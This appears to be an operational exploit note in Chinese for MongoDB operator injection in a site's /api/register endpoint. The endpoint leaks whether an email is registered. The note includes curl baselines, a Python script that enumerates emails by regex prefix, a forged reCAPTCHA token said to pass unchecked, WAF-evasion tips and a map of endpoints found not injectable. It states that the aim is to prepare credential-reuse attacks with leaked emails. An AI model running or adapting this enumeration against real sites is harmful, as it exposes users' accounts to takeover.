# /api/register 的 email 未做类型校验：Mongo 操作符对象直入查询 → 已注册邮箱布尔 oracle

## 原理
Next.js/NextAuth + MongoDB 站点，注册接口把 `req.body.email` 原样塞进 `User.findOne({ email: <值> })`。
传 JSON 对象（而非字符串）时 Mongoose 按操作符解释，查询结果决定分支，形成稳定二态：

| 输入 email | 响应 | 语义 |
|---|---|---|
| `"someone@known.com"`（已注册） | 400 `{"message":"User already exists"}` | 命中 |
| `"brandnew@x.com"`（未注册） | 400 `{"message":"Error creating user"}` 或 200 `User created` | 未命中 |
| `{"$in":["known@x.com"]}` | 400 `User already exists` | 操作符被解释 |
| `{"$in":["zzz_nomatch@x.com"]}` | 400 `Error creating user` | 二分成立 |
| `{"$regex":"^probe"}` | 400 `User already exists` | 前缀可逐字符枚举 |
| `{"$regex":"^zzzq"}` | 400 `Error creating user` | 同上 |

⇒ 零凭据即可批量枚举站内已注册邮箱；配合同站已泄露的封禁邮箱/订单买家邮箱 → 凭据复用验证的前置。

## 前置
- 无需任何账号 / Cookie
- reCAPTCHA 可用任意 `03AGdBq2` 开头 48 位伪造串（同站已确认服务端不校验）
- 请求体必须字段齐全：name / email / password / confirmpassword / recaptchaToken（缺字段会被前置校验挡住，产生假阴性）
- 直连 `--noproxy '*'`（走住宅代理易被 WAF 挑战页污染负样本）

## 最小复现（curl）
```bash
B=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 阳性基线：字符串形式的已注册邮箱 → 400 {"message":"User already exists"}
# 阴性基线：字符串形式的全新邮箱   → 400 {"message":"Error creating user"}（或 200 User created）
# 操作符命中：email={"$in":["<known@email>"]} → 400 User already exists
# 操作符不命中：email={"$in":["zzz_nomatch_98765@example.com"]} → 400 Error creating user
```

## 批量枚举（python）
```python
import json, string, time, urllib.request, urllib.error

B = "https://<TARGET>"
REG = B + "/api/register"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0"
TS = "03AGdBq2" + "x" * 40          # 任意 48 位伪造串

def probe(email_obj, delay=0.4):
    body = json.dumps({
        "name": "Probe", "email": email_obj,
        "password": "Str0ng!Passw0rd#2026", "confirmpassword": "Str0ng!Passw0rd#2026",
        "recaptchaToken": TS,
    }).encode()
    req = urllib.request.Request(REG, data=body, method="POST",
        headers={"Content-Type": "application/json", "User-Agent": UA, "Origin": B})
    try:
        return urllib.request.urlopen(req, timeout=20).read().decode()
    except urllib.error.HTTPError as e:
        return e.read().decode()
    finally:
        time.sleep(delay)

hit = lambda eo: "already exists" in probe(eo)     # True = 存在

# 1) 直接判定候选邮箱
for e in ["admin@x.com", "info@x.com", "someone@x.com"]:
    print(e, hit({"$in": [e]}))

# 2) 前缀逐字符枚举
known = ""
for _ in range(40):
    for c in string.ascii_lowercase + string.digits + "._-@":
        if hit({"$regex": "^" + known + c}):
            known += c; print("prefix:", known); break
    else:
        break
```

## 判据
- 成立：`{"$in":[<任意串>]}` 与同串的字符串形式返回**完全相同**的分支；且 `$regex "^a"` 与 `"^zzzq"` 两态可分
- 二分有效性用「字符串版真实已注册邮箱 → User already exists」「字符串版随机新邮箱 → User created / Error creating user」做双向基线校准
- 证伪：对象型 email 被拒为 400 类型错误 / 500；或两种操作符返回同一文案

## 阴性边界（同站其它端点无此面，别浪费时间）
- `/api/login`：email 传对象一律 400 `Email is required`
- `/api/auth/callback/credentials`：email 对象（含 `$regex:^真实邮箱$` + 正确口令）一律 401，无 session-token
- `/api/reset_password`、`/api/verify-email`：token 传对象与字符串错误值同形（无差分）
- `$where` 不可用：`{"$where":"true"}` / `"false"` / `"sleep(1000)||1"` 全部 500 空体（Mongoose 默认禁用或 sandbox）

## 常见失败原因
- 漏 `recaptchaToken` / password 不一致 → 前置校验先失败，被误判成「不可注入」
- 只发对象不发字符串基线 → 无法区分「操作符生效」与「全部报同一种错」
- 逐字符枚举没控速 → 触发限流后返回被污染，需在脚本里加固定 delay 并复测命中项
- 单次注册成功会真的建号（字符串新邮箱），批量跑时注意别把目标库灌满